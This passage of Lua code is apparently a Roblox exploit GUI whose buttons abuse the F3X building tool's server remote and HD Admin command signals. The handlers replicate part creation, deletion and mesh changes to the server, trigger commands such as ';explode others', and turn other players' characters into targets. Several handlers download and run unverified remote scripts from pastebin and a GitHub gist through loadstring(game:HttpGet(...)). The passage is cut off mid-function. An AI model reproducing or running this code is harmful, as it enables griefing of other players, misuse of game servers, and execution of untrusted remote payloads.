			task.spawn(function() resize(v, Vector3.new(0, 0, 0), v.CFrame) end)
			task.spawn(function() SetMesh(v, "1527559") end)
			task.spawn(function()
				_( {
					"SyncMesh",
					{
						{
							Part = v,
							VertexColor = vector.create(2, 0, 0)
						}
					}
				})
			end)
			task.spawn(function()
				_( {
					"SyncMesh",
					{
						{
							Part = v,
							TextureId = "rbxassetid://" .. id
						}
					}
				})
			end)
			task.spawn(function()
				_( {
					"SyncMesh",
					{
						{
							Part = v,
							Scale = Vector3.new(-3000, -1000, -3000)
						}
					}
				})
			end)
			task.spawn(function()
				_( {"SetLocked", {v}, true} )
			end)
	
			local rotationAngle = 5
			local rotationSpeed = math.rad(20)
			RunService.Heartbeat:Connect(function(deltaTime)
				rotationAngle = rotationAngle + rotationSpeed * deltaTime
				local rotation = CFrame.Angles(0, rotationAngle, 0)
				local cf = CFrame.new(v.Position) * rotation
				task.spawn(function()
					_( {
						"SyncMove",
						{
							{
								Part = v,
								CFrame = cf
							}
						}
					})
				end)
			end)
		end
	
		Sky("1529455")
	
		-- Death loop
		while true do
			task.wait(0.1)
			if humanoid.Health <= 0 then
				RequestCommand:InvokeServer(";titler me BAD CHOICE")
	
				_( {
					"Clone",
					{ char.Head },
					workspace.Terrain
				})
				task.wait(0.1)
				local bg = workspace.Terrain:FindFirstChild("Head")
				if bg then
					task.spawn(function()
						local face = bg:FindFirstChild("face")
						if face then DestroyPart(face) end
					end)
					task.spawn(function() SetTrans(bg, 1) end)
				end
	
				local jb = char:FindFirstChild("johnbeep")
				if jb then
					_( {
						"Clone",
						{ jb },
						workspace.Terrain
					})
					task.spawn(function()
						local tjb = workspace.Terrain:FindFirstChild("johnbeep")
						if tjb then
							_( {
								"SyncMesh",
								{
									{
										Part = tjb,
										VertexColor = vector.create(0, 0, 0)
									}
								}
							})
						end
					end)
					task.spawn(function()
						local tjb = workspace.Terrain:FindFirstChild("johnbeep")
						if tjb then
							_( {
								"SyncMesh",
								{
									{
										Part = tjb,
										Scale = Vector3.new(-50000, -50000, -50000)
									}
								}
							})
						end
					end)
				end
	
				RequestCommand:InvokeServer(";explode others")
				RequestCommand:InvokeServer(";music 17717379222")
				RequestCommand:InvokeServer(";volume 10")
				task.wait(4)
				RequestCommand:InvokeServer(";music 19094700")
				RequestCommand:InvokeServer(";pitch 0.5")
				RequestCommand:InvokeServer(";volume 3")
				task.wait(0.8)
				RequestCommand:InvokeServer(";fogcolor black")
				RequestCommand:InvokeServer(";fog 3000")
				break
			end
		end
	end)
end;
task.spawn(C_7f);
-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
local function C_81()
local script = G2L["81"];
	script.Parent.MouseButton1Click:Connect(function()
		--[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
		local ReplicatedStorage = game:GetService("ReplicatedStorage")
		local rq = ReplicatedStorage:WaitForChild("HDAdminHDClient").Signals.RequestCommandSilent
		local player = game.Players.LocalPlayer
		if not player.Backpack:FindFirstChild("SuperFlyGoldBoombox") then
			rq:InvokeServer(";gear me 212641536")
		end
		wait(0.8)
		local char = player.Character
		local hum = char.Humanoid
		local hed = char.Head
		local tool
		char.Animate.Disabled = false
		for i,v in player:GetDescendants() do
			if v.Name == "SyncAPI" then
				tool = v.Parent
			end
		end
		for i,v in game.ReplicatedStorage:GetDescendants() do
			if v.Name == "SyncAPI" then
				tool = v.Parent
			end
		end
		--craaa
		remote = tool.SyncAPI.ServerEndpoint
		function _(args)
			remote:InvokeServer(unpack(args))
		end
	
	
		function SetCollision(part,boolean)
			local args = {
				[1] = "SyncCollision",
				[2] = {
					[1] = {
						["Part"] = part,
						["CanCollide"] = boolean
					}
				}
			}
			_(args)
		end
		function SetAnchor(boolean,part)
			local args = {
				[1] = "SyncAnchor",
				[2] = {
					[1] = {
						["Part"] = part,
						["Anchored"] = boolean
					}
				}
			}
			_(args)
		end
		function CreatePart(cf,parent)
			local args = {
				[1] = "CreatePart",
				[2] = "Normal",
				[3] = cf,
				[4] = parent
			}
			_(args)
		end
		function DestroyPart(part)
			local args = {
				[1] = "Remove",
				[2] = {
					[1] = part
				}
			}
			_(args)
		end
		function MovePart(part,cf)
			local args = {
				[1] = "SyncMove",
				[2] = {
					[1] = {
						["Part"] = part,
						["CFrame"] = cf
					}
				}
			}
			_(args)
		end
		local TweenService = game:GetService("TweenService")
	
		function smoothMove(part, cf)
			tweenInfo = TweenInfo.new(0.5, Enum.EasingStyle.Linear)
	
			local tween = TweenService:Create(part, tweenInfo, {CFrame = cf})
			tween:Play()
	
			tween.Completed:Connect(function()
				local args = {
					[1] = "SyncMove",
					[2] = {
						[1] = {
							["Part"] = part,
							["CFrame"] = cf
						}
					}
				}
				_(args) 
			end)
		end
	
		function Resize(part,size,cf)
			local args = {
				[1] = "SyncResize",
				[2] = {
					[1] = {
						["Part"] = part,
						["CFrame"] = cf,
						["Size"] = size
					}
				}
			}
			_(args)
		end
		function AddMesh(part)
			local args = {
				[1] = "CreateMeshes",
				[2] = {
					[1] = {
						["Part"] = part
					}
				}
			}
			_(args)
		end
		function reflect(part,int)
			local args = {
				[1] = "SyncMaterial",
				[2] = {
					[1] = {
						["Part"] = part,
						["Reflectance"] = int
					}
				}
			}
			_(args)
		end
		function SetMesh(part,meshid,offset)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["MeshId"] = "rbxassetid://"..meshid,
						["Offset"] = offset
					}
				}
			}
			_(args)
		end
		function SetTexture(part, texid)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["TextureId"] = "rbxassetid://"..texid
					}
				}
			}
			_(args)
		end
		function breakWelds(part)
			local welds = {}
			for _, weld in ipairs(part:GetDescendants()) do
				if weld:IsA("WeldConstraint") or weld:IsA("Weld") or weld:IsA("Motor6D") then
					table.insert(welds, weld)
				end
			end
	
			if #welds == 0 then
				return false
			end
	
			local args = {
				"RemoveWelds",
				welds
			}
			_(args)
			return true
		end
		function SetName(part, stringg)
			local args = {
				[1] = "SetName",
				[2] = {
					[1] = part
				},
				[3] = stringg
			}
	
			_(args)
		end
		function MeshResize(part,size)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["Scale"] = size
					}
				}
			}
			_(args)
		end
		function Weld(part1, part2,lead)
			local args = {
				[1] = "CreateWelds",
				[2] = {
					[1] = part1,
					[2] = part2
				},
				[3] = lead
			}
			_(args)
	
		end
		function SetLocked(part,boolean)
			local args = {
				[1] = "SetLocked",
				[2] = {
					[1] = part
				},
				[3] = boolean
			}
			_(args)
		end
	
		function SetTrans(part,int)
			local args = {
				[1] = "SyncMaterial",
				[2] = {
					[1] = {
						["Part"] = part,
						["Transparency"] = int
					}
				}
			}
			_(args)
		end
		function SetM3sh(part,meshid)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["MeshId"] = meshid,
					}
				}
			}
			_(args)
		end
		function SetTexture(part, texid)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["TextureId"] = "rbxassetid://"..texid
					}
				}
			}
			_(args)
		end
		function SetT3xture(part, texid)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["TextureId"] = texid
					}
				}
			}
			_(args)
		end
		function ClonePart(part,parent)
			local args = {
				[1] = "Clone",
				[2] = {
					[1] = part
				},
				[3] = parent
			}
	
			return remote:InvokeServer(unpack(args))
		end
		function sound(id,parent,name)
			a = player.Backpack.SuperFlyGoldBoombox
			r=player.Backpack.SuperFlyGoldBoombox.Handle
			a.Parent = char
			task.spawn(function()
				SetTrans(r,1)
			end)
			local erg = {"Activate", vector.create(0, 0, 0)}
			a:WaitForChild("Remote"):FireServer(unpack(erg))
			wait(0.7)
			local erg = {"PlaySong",id}
			a:WaitForChild("Remote"):FireServer(unpack(erg))
			ClonePart(r,parent)
			wait(0.3)
			a.Parent = player.Backpack
			w=parent.Handle
			task.spawn(function()
				SetAnchor(true,w)
			end)
			task.spawn(function()
				SetTrans(w,1)
			end)
			task.spawn(function()
				Resize(w,Vector3.new(),parent.CFrame)
			end)
			spawn(function()
				SetName(w,name)
			end)
			task.spawn(function()
				Weld(w,parent,parent)
			end)
			wait(0.2)
			task.spawn(function()
				SetAnchor(false,w)
			end)
			local sound =w.Sound 
		end
		function mate(part,int)
			local args = {
				[1] = "SyncMaterial",
				[2] = {
					[1] = {
						["Part"] = part,
						["Material"] = int
					}
				}
			}
			_(args)
		end
		function CreateSpotlight(part)
			local args = {
				[1] = "CreateLights",
				[2] = {
					[1] = {
						["Part"] = part,
						["LightType"] = "SpotLight"
					}
				}
			}
			_(args)
		end
		function SyncLighting(part,brightness)
			local args = {
				[1] = "SyncLighting",
				[2] = {
					[1] = {
						["Part"] = part,
						["LightType"] = "SpotLight",
						["Brightness"] = brightness
					}
				}
			}
			_(args)
		end
		function Color(part,color)
			local args = {
				[1] = "SyncColor",
				[2] = {
					[1] = {
						["Part"] = part,
						["Color"] = color --[[Color3]],
						["UnionColoring"] = false
					}
				}
			}
			_(args)
		end
		function SpawnDecal(part,side)
			local args = {
				[1] = "CreateTextures",
				[2] = {
					[1] = {
						["Part"] = part,
						["Face"] = side,
						["TextureType"] = "Decal"
					}
				}
			}
	
			_(args)
		end
		function AddDecal(part,asset,side)
			local args = {
				[1] = "SyncTexture",
				[2] = {
					[1] = {
						["Part"] = part,
						["Face"] = side,
						["TextureType"] = "Decal",
						["Texture"] = "rbxasset://".. asset
					}
				}
			}
			_(args)
		end
		function AddD3cal(part,asset,side)
			local args = {
				[1] = "SyncTexture",
				[2] = {
					[1] = {
						["Part"] = part,
						["Face"] = side,
						["TextureType"] = "Decal",
						["Texture"] = asset
					}
				}
			}
			_(args)
		end
		clr=Color3.fromRGB(155,0,255)
		function light(part)
			local args = {
				"CreateLights",
				{
					{
						["Part"] = part,
						["LightType"] = "PointLight"
					}
				}
			}
			_(args)
			local args2 = {
				"SyncLighting",
				{
					{
						["Part"] = part,
						["LightType"] = "PointLight",
						["Color"] = clr,
						["Range"] = 10,
						["Brightness"] = 7,
					}
				}
			}
			_(args2)
		end
	
		for i,v in char:GetDescendants() do
			if v:IsA("BasePart") then
				task.defer(function()
					SetTrans(v,1)
				end)
			end
		end
		for i,v in char:GetDescendants() do
			if v:IsA("Decal") then
				task.defer(function()
					DestroyPart(v)
				end)
			end
		end
		for i,v in char:GetDescendants() do
			if v:IsA("BasePart") then
				v.Anchored=true
			end
		end
	
		sound(1080752200,char.HumanoidRootPart,"Static")
		local Scythe1 = remote:InvokeServer("CreatePart","Normal",CFrame.new(0,0,0),char)
		task.defer(function()
			AddMesh(Scythe1)
		end)
		task.defer(function()
			SetMesh(Scythe1,"134254117607114", Vector3.new(0, 0, 0))
		end)
		task.defer(function()
			SetName(Scythe1,"Scythe1")
		end)
		task.defer(function()
			Color(Scythe1, Color3.new(0,0,0))
		end)
		task.defer(function()
			SetCollision(Scythe1,false)
		end)
		task.defer(function()
			Resize(Scythe1, Vector3.new(8.551, 0.654, 7.861),Scythe1.CFrame)
		end)
	
		local Neon = remote:InvokeServer("CreatePart","Normal",CFrame.new(0,0,0),char)
		spawn(function()
			AddMesh(Neon)
		end)
		task.defer(function()
			SetMesh(Neon,"108303781621285", Vector3.new(0,0,0))
		end)
		task.defer(function()
			SetName(Neon,"Neon")
		end)
		task.defer(function()
			light(Neon)
		end)
		task.defer(function()
			mate(Neon,Enum.Material.Neon)
		end)
		task.defer(function()
			Resize(Neon, Vector3.new(8.551, 0.654, 7.861),Neon.CFrame)
		end)
		task.defer(function()
			Color(Neon,clr)
		end)
	
		cf=CFrame.new()
		local larm = char["Left Arm"]
		local rarm = char["Right Arm"]
		local lleg = char["Left Leg"]
		local rleg = char["Right Leg"]
		local trs= char.Torso
		local hd = char.Head
	
		nlarm = remote:InvokeServer("CreatePart","Normal",cf,char)
		nrarm = remote:InvokeServer("CreatePart","Normal",cf,char)
		nlleg = remote:InvokeServer("CreatePart","Normal",cf,char)
		nrleg = remote:InvokeServer("CreatePart","Normal",cf,char)
		ntrs = remote:InvokeServer("CreatePart","Normal",cf,char)
		nhd = remote:InvokeServer("CreatePart","Normal",cf,char)
	
	
		task.defer(function()
			Resize(nlarm, larm.Size, larm.CFrame)
		end)
		task.defer(function()
			Resize(nrarm, rarm.Size, rarm.CFrame)
		end)
		task.defer(function()
			Resize(nlleg, lleg.Size, lleg.CFrame)
		end)
		task.defer(function()
			Resize(nrleg, rleg.Size, rleg.CFrame)
		end)
		task.defer(function()
			Resize(ntrs, trs.Size, trs.CFrame)
		end)
		task.defer(function()
			Resize(nhd, hd.Size, hd.CFrame)
		end)
	
	
		task.defer(function()
			Color(nlarm, larm.Color)
		end)
		task.defer(function()
			Color(nrarm, rarm.Color)
		end)
		task.defer(function()
			Color(nlleg, lleg.Color)
		end)
		task.defer(function()
			Color(nrleg, rleg.Color)
		end)
		task.defer(function()
			Color(ntrs, trs.Color)
		end)
		task.defer(function()
			Color(nhd, hd.Color)
		end)
	
		task.defer(function()
			SetCollision(nlarm, false)
		end)
		task.defer(function()
			SetCollision(nrarm, false)
		end)
		task.defer(function()
			SetCollision(nlleg, false)
		end)
		task.defer(function()
			SetCollision(nrleg, false)
		end)
		task.defer(function()
			SetCollision(ntrs, false)
		end)
		task.defer(function()
			SetCollision(nhd, false)
		end)
		task.defer(function()
			SetCollision(Neon, false)
		end)
		task.defer(function()
			SetCollision(Scythe1, false)
		end)
	
		task.defer(function()
			AddMesh(nhd)
		end)
		task.defer(function()
			MeshResize(nhd, Vector3.new(1.25,1.25,1.25))
		end)
		if hd:FindFirstChildOfClass("SpecialMesh") then
			if hd:FindFirstChildOfClass("SpecialMesh").MeshType == Enum.MeshType.FileMesh then
				mesh=hd:FindFirstChildOfClass("SpecialMesh")
				task.defer(function()
					SetM3sh(nhd,mesh.MeshId)
				end)
				task.defer(function()
					MeshResize(nhd,mesh.Scale)
				end)
			end
		end
	
		task.defer(function()
			SpawnDecal(nhd,Enum.NormalId.Front)
		end)
		if hd:FindFirstChildOfClass("Decal") then
			local face = hd:FindFirstChildOfClass("Decal")
			if face.Texture ~= "rbxasset://textures/face.png" then
				task.defer(function()
					AddD3cal(nhd, face.Texture, Enum.NormalId.Front)
				end)
			else
				task.defer(function()
					AddDecal(nhd, "textures/face.png", Enum.NormalId.Front)
				end)
			end
		end
	
		local accs = {}
	
		for i,v in char:GetDescendants() do
			if v:IsA("Accessory") then
				if v:FindFirstChild("Handle") then
					local orig = v.Handle:FindFirstChildOfClass("SpecialMesh")
					local acc = remote:InvokeServer("CreatePart","Normal",cf,char)
	
					task.defer(function()
						AddMesh(acc)
					end)
					task.defer(function()
						SetM3sh(acc,orig.MeshId)
					end)
					task.defer(function()
						SetCollision(acc,false)
					end)
					task.defer(function()
						SetT3xture(acc,orig.TextureId)
					end)
					task.defer(function()
						MeshResize(acc,orig.Scale)
					end)
	
					table.insert(accs, {acc = v,part = acc,lcf =v.Handle.CFrame})
				end 
			end
		end
		task.defer(function()
			AddMesh(nlarm)
		end)
		task.defer(function()
			SetMesh(nlarm,"127739625807358")
		end)
	
	
		task.defer(function()
			AddMesh(nrarm)
		end)
		task.defer(function()
			SetMesh(nrarm,"127739625807358")
		end)
		task.defer(function()
			AddMesh(ntrs)
		end)
		task.defer(function()
			SetMesh(ntrs,"2027989253")
		end)
		task.defer(function()
			AddMesh(nlleg)
		end)
		task.defer(function()
			SetMesh(nlleg,"127739625807358")
		end)
		task.defer(function()
			AddMesh(nrleg)
		end)
		task.defer(function()
			SetMesh(nrleg,"127739625807358")
		end)
	
	
		task.defer(function()
			-- anims
			loadstring(game:HttpGet("https://gist.github.com/Kotyara19k-Doorsspawner/2c02b92a4e32c552566962c8e2d42284/raw/b6ca0a5626e8494e858eaeab5c9c7bf082444c28/soulreaper"))()
		end)
		wait(2)
		scythe=char.Scythe
	
		for i,v in char:GetDescendants() do
			if v:IsA("BasePart") then
				if v.Name ~='Part' then
					if v.Name~='Neon' then
						if v.Name~='Scythe1' then
							v.Anchored=false
						end
					end
				end
			end
		end
	
		game:GetService("RunService").Heartbeat:connect(function(deltaTime)
	
			local smoothFactor = math.clamp(deltaTime * 30, 0, 1)
			hd1 = hd.CFrame:Lerp(hd.CFrame, smoothFactor)
			trs1 = trs.CFrame:Lerp(trs.CFrame, smoothFactor)
			larm1 = larm.CFrame:Lerp(larm.CFrame, smoothFactor)
			rarm1 = rarm.CFrame:Lerp(rarm.CFrame, smoothFactor)
			lleg1 = lleg.CFrame:Lerp(lleg.CFrame, smoothFactor)
			rleg1 = rleg.CFrame:Lerp(rleg.CFrame, smoothFactor)
	
			task.defer(function()
				MovePart(nhd,hd1)
			end)
			task.defer(function()
				MovePart(ntrs,trs1)
			end)
			task.defer(function()
				MovePart(nlarm,larm1)
			end)
			task.defer(function()
				MovePart(nrarm,rarm1)
			end)
			task.defer(function()
				MovePart(nlleg,lleg1)
			end)
			task.defer(function()
				MovePart(nrleg,rleg1)
			end)
			for _, data in pairs(accs) do
				local tcf = data.acc.Handle.CFrame
				data.lcf = data.lcf:Lerp(tcf, 1)
				task.defer(function()
					MovePart(data.part, data.lcf)
				end)
			end
		end)
		local lastScytheCF, lastNeonCF
	
		task.defer(function()
			game:GetService("RunService").Heartbeat:connect(function(deltaTime)
				local smoothFactor = math.clamp(deltaTime * 30, 0, 1)
	
				local targetCF1 = scythe:GetChildren()[2].CFrame * CFrame.new(3.8, 0, 0.8)
				lastScytheCF = (lastScytheCF or targetCF1):Lerp(targetCF1, smoothFactor)
	
	
				local targetCF2 = lastScytheCF * CFrame.new(0.330, 0, 0.009)
				lastNeonCF = (lastNeonCF or targetCF2):Lerp(targetCF2, smoothFactor)
	
				task.defer(function()
					MovePart(Scythe1, lastScytheCF)
				end)
				task.defer(function()
					MovePart(Neon, lastNeonCF)
				end)
			end)
		end)
		mouse.Button1Down:connect(function()
			local hitPlayer = nil
			local cnect
	
			function ontc(other)
				local hitChar = other.Parent 
				if not hitChar then return end
	
				local otherPlayer = game.Players:GetPlayerFromCharacter(hitChar)
				if otherPlayer and otherPlayer ~= game.Players.LocalPlayer then
					hitPlayer = otherPlayer
					if hitPlayer.Character and hitPlayer.Character:FindFirstChild("Humanoid") then
						task.defer(function()
							Resize(hitPlayer.Character.Head,hitPlayer.Character.Head.Size,hitPlayer.Character.Head.CFrame)
						end)
					end
				end
			end
			cnect = Scythe1.Touched:connect(ontc)
			wait(0.15)
			if cnect then
				cnect:Disconnect()
			end
		end)
	end)
end;
task.spawn(C_81);
-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
local function C_83()
local script = G2L["83"];
	script.Parent.MouseButton1Click:Connect(function()
		--[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
	--[[
	
	mesh disco f3x
	
	made by fro0kidd
	
	not remove credits pls
	
	--]]
	
		local player = game.Players.LocalPlayer
		local char = player.Character
	
		local tool
		for _, v in ipairs(player:GetDescendants()) do
			if v.Name == "SyncAPI" then
				tool = v.Parent
				break
			end
		end
		if not tool then
			for _, v in ipairs(game.ReplicatedStorage:GetDescendants()) do
				if v.Name == "SyncAPI" then
					tool= v.Parent
					break
				end
			end
		end
		if not tool then
			warn("yo ur not have f3x")
			return
		end
	
		remote = tool.SyncAPI.ServerEndpoint
	
		function _(args)
			spawn(function()
				local success, result
				if remote:IsA("RemoteFunction") then
					success, result = pcall(function()
						return remote:InvokeServer(unpack(args))
					end)
				else
					remote:FireServer(unpack(args))
					success = true
				end
			end)
		end
	
		function DestroyPart(part)
			local args = {
				[1] = "Remove",
				[2] = {
					[1] = part
				}
			}
			_(args)
		end
	
		function AddMesh(part)
			local args = {
				[1] = "CreateMeshes",
				[2] = {
					[1] = {
						["Part"] = part
					}
				}
			}
			_(args)
		end
	
		function SetMeshType(part, meshType)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["MeshType"] = meshType
					}
				}
			}
			_(args)
		end
	
		function SetColor(part, color)
			local args = {
				[1] = "SyncColor",
				[2] = {
					[1] = {
						["Part"] = part,
						["Color"] = color,
						["UnionColoring"] = false
					}
				}
			}
			_(args)
		end
	
		characterParts = {}
	
		for _, v in ipairs(player.Character:GetDescendants()) do
			if v:IsA("BasePart")
				and v.Name ~= "HumanoidRootPart"
				and not v:FindFirstAncestorOfClass("Accessory") then
	
				table.insert(characterParts, v)
	
				for _, child in ipairs(v:GetDescendants()) do
					if child:IsA("SpecialMesh") or child:IsA("BlockMesh") or child:IsA("CylinderMesh") then
						DestroyPart(child)
					end
				end
	
				AddMesh(v)
			end
		end
		_G.MeshLoopID = (_G.MeshLoopID or 0) + 1
		local myLoop = _G.MeshLoopID
		while myLoop == _G.MeshLoopID do
			for _, part in ipairs(characterParts) do
				local n = math.random(1, 6)
				local randomMesh
	
				if n == 1 then
					randomMesh = Enum.MeshType.Brick
				elseif n == 2 then
					randomMesh = Enum.MeshType.Cylinder
				elseif n == 3 then
					randomMesh = Enum.MeshType.Head
				elseif n == 4 then
					randomMesh = Enum.MeshType.Sphere
				elseif n == 5 then
					randomMesh = Enum.MeshType.Wedge
				else
					randomMesh = Enum.MeshType.Torso
				end
	
				SetMeshType(part, randomMesh)
				SetColor(part, Color3.new(math.random(), math.random(), math.random()))
			end
	
			wait(0.1)
		end
	end)
end;
task.spawn(C_83);
-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
local function C_85()
local script = G2L["85"];
	local button = script.Parent
	
	button.MouseButton1Click:Connect(function()
		local RS = game:GetService("ReplicatedStorage")
		local hd = RS:FindFirstChild("HDAdminHDClient")
		if not hd then
			warn("HD Admin is not loaded in this game")
			return
		end
		local RequestCommand = hd.Signals.RequestCommand
	
		RequestCommand:InvokeServer(";r6")
		RequestCommand:InvokeServer(":r6")
		RequestCommand:InvokeServer("/r6")
	end)
end;
task.spawn(C_85);
-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
local function C_87()
local script = G2L["87"];
	local button = script.Parent
	
	button.MouseButton1Click:Connect(function()
		local RS = game:GetService("ReplicatedStorage")
		local hd = RS:FindFirstChild("HDAdminHDClient")
		if not hd then
			warn("HD Admin is not loaded in this game")
			return
		end
		local RequestCommand = hd.Signals.RequestCommand
	
		RequestCommand:InvokeServer(";re")
		RequestCommand:InvokeServer(":re")
		RequestCommand:InvokeServer("/re")
	end)
end;
task.spawn(C_87);
-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
local function C_89()
local script = G2L["89"];
	local button = script.Parent
	
	button.MouseButton1Click:Connect(function()
		local RS = game:GetService("ReplicatedStorage")
		local hd = RS:FindFirstChild("HDAdminHDClient")
		if not hd then
			warn("HD Admin is not loaded in this game")
			return
		end
		local RequestCommand = hd.Signals.RequestCommand
	
		RequestCommand:InvokeServer(";r15")
		RequestCommand:InvokeServer(":r15")
		RequestCommand:InvokeServer("/r15")
	end)
end;
task.spawn(C_89);
-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
local function C_8b()
local script = G2L["8b"];
	script.Parent.MouseButton1Click:Connect(function()
		--[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
		loadstring(game:HttpGet("https://pastebin.com/raw/RjdgsM1U"))()
	end)
end;
task.spawn(C_8b);
-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
local function C_8d()
local script = G2L["8d"];
	script.Parent.MouseButton1Click:Connect(function()
		--[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
		loadstring(game:HttpGet("https://pastebin.com/raw/RjdgsM1U"))()
	end)
end;
task.spawn(C_8d);
-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
local function C_8f()
local script = G2L["8f"];
	script.Parent.MouseButton1Click:Connect(function()
		--[[
		WARNING: Heads up! This script has not been verified by ScriptBlox. Use at your own risk!
	]]
		local player = game.Players.LocalPlayer
		local char = player.Character
	
		function tool()
	
			for _, v in ipairs(player.Backpack:GetChildren()) do
				if v:FindFirstChild("SyncAPI") then
					return v
				end
			end
			for _, v in ipairs(char:GetChildren()) do
				if v:FindFirstChild("SyncAPI") then
					return v
				end
			end
	
			return nil
		end
	
		local f3x = tool()
		if not f3x then
			warn("you dont have f3x skid")
		end
		local syncapi = f3x.SyncAPI
		local serverendpoint = syncapi.ServerEndpoint
	
		local function makemesh(part)
			local args = {
				[1] = "CreateMeshes",
				[2] = {
					[1] = {
						["Part"] = part
					}
				}
			}
			serverendpoint:InvokeServer(unpack(args))
		end
	
		--crrreee
	
		local function syncmeshtexture(part, id)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["TextureId"] =	"rbxassetid://"..id
					}
				}
			}
			serverendpoint:InvokeServer(unpack(args))
		end
	
		local function synctrans(part,int)
			local args = {
				[1] = "SyncMaterial",
				[2] = {
					[1] = {
						["Part"] = part,
						["Transparency"] = int
					}
				}
			}
			serverendpoint:InvokeServer(unpack(args))
		end
	
		local function syncmeshsize(part, vectora)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["Scale"] = vectora
					}
				}
			}
			serverendpoint:InvokeServer(unpack(args))
		end
	
		local function setcollision(part, booleana)
			local args = {
				[1] = "SyncCollision",
				[2] = {
					[1] = {
						["Part"] = part,
						["CanCollide"] = booleana
					}
				}
			}
			serverendpoint:InvokeServer(unpack(args))
		end
	
		local function syncmeshid(part, id)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["MeshId"] = "rbxassetid://"..id
					}
				}
			}
			serverendpoint:InvokeServer(unpack(args))
		end
	
		function setweld(p1, p2, lead)
			local args = {
				"CreateWelds",
				{
					p1,
					p2
				},
				lead
			}
			serverendpoint:InvokeServer(unpack(args))
		end
	
		local function name(part, stringa)
			local args = {
				[1] = "SetName",
				[2] = {
					[1] = part
				},
				[3] = stringa
			}
			serverendpoint:InvokeServer(unpack(args))
		end
	
		local function setanchor(part, boolean)
			local args = {
				[1] = "SyncAnchor",
				[2] = {
					[1] = {
						["Part"] = part,
						["Anchored"] = boolean
					}
				}
			}
			serverendpoint:InvokeServer(unpack(args))
		end
	
		local function resize(part,size,cf)
			local args = {
				[1] = "SyncResize",
				[2] = {
					[1] = {
						["Part"] = part,
						["CFrame"] = cf,
						["Size"] = size
					}
				}
			}
			serverendpoint:InvokeServer(unpack(args))
		end
	
		function deletehead(part)
			local h = {
				"Remove",
				{
					part
				}
			}
			serverendpoint:InvokeServer(unpack(h))
		end
	
		local function addSmoke(part, color, size)
	
			local argsCreate = {
				[1] = "CreateDecorations",
				[2] = {
					[1] = {
						["Part"] = part,
						["DecorationType"] = "Smoke"
					}
				}
			}
	
	
			local argsSync = {
				[1] = "SyncDecorate",
				[2] = {
					[1] = {
						["Part"] = part,
						["DecorationType"] = "Smoke",
						["Size"] = size,
						["Color"] = color,
					}
				}
			}
	
	
			serverendpoint:InvokeServer(unpack(argsCreate))
			serverendpoint:InvokeServer(unpack(argsSync))
		end
	
		function createspotlight(part)
			local args = {
				[1] = "CreateLights",
				[2] = {
					[1] = {
						["Part"] = part,
						["LightType"] = "SpotLight"
					}
				}
			}
			serverendpoint:InvokeServer(unpack(args))
		end
		function synclighting(part,brightness)
			local args = {
				[1] = "SyncLighting",
				[2] = {
					[1] = {
						["Part"] = part,
						["LightType"] = "SpotLight",
						["Brightness"] = brightness
					}
				}
			}
			serverendpoint:InvokeServer(unpack(args))
		end
	
	
		-- train
	
	
		for _, v in ipairs(char:GetChildren()) do
			if v:IsA("BasePart") or v:IsA("MeshPart") then
				spawn(function()
					v.Anchored = true
				end)
			end
		end
	
	
	
		spawn(function()
			local hrp = char.HumanoidRootPart
			local trainpart = serverendpoint:InvokeServer("CreatePart", "Normal", hrp.CFrame * CFrame.new(0,-7,0), char)
			local torso = char:FindFirstChild("Torso")
			local t = torso.CFrame + Vector3.new(0, -2, 0)
			local smoke = serverendpoint:InvokeServer("CreatePart", "Normal", t, torso)
	
	
			function xd()
	
	
				spawn(function()
	
	
					local args = {
						[1] = "SyncMaterial",
	
						[2] = {
	
							[1] = {
	
								["Part"] = game:GetService("Players").LocalPlayer.Character.Torso,
	
								["Transparency"] = 1
	
							},
	
							[2] = {
	
								["Part"] = game:GetService("Players").LocalPlayer.Character:FindFirstChild("Left Leg"),
	
								["Transparency"] = 1
	
							},
	
							[3] = {
	
								["Part"] = game:GetService("Players").LocalPlayer.Character.HumanoidRootPart,
	
								["Transparency"] = 1
	
							},
	
							[4] = {
	
								["Part"] =
									game:GetService("Players").LocalPlayer.Character:FindFirstChild("Right Leg"),
	
								["Transparency"] = 1
	
							},
	
							[5] = {
	
								["Part"] = game:GetService("Players").LocalPlayer.Character:FindFirstChild("Right Arm"),
	
								["Transparency"] = 1
	
							},
	
							[6] = {
	
								["Part"] =
									game:GetService("Players").LocalPlayer.Character:FindFirstChild("Left Arm"),
								["Transparency"] = 1
	
							},
	
							[7] = {
	
								["Part"] = game:GetService("Players").LocalPlayer.Character.Head,
	
								["Transparency"] = 1
	
							},
	
						}
	
					}
	
	
					serverendpoint:InvokeServer(unpack(args))
	
	
				end)
			end
	
	
			spawn(function()
				setcollision(trainpart, false) --[[ or ]] trainpart.CanCollide = false
			end)
			spawn(function()
				resize(trainpart, Vector3.new(5,5,10), hrp.CFrame)
			end)
			spawn(function()
				setweld(trainpart, hrp, trainpart)
			end)
			spawn(function()
				makemesh(trainpart)
			end)
			spawn(function()
				syncmeshsize(trainpart, Vector3.new(2,2,2))
			end)
			spawn(function()
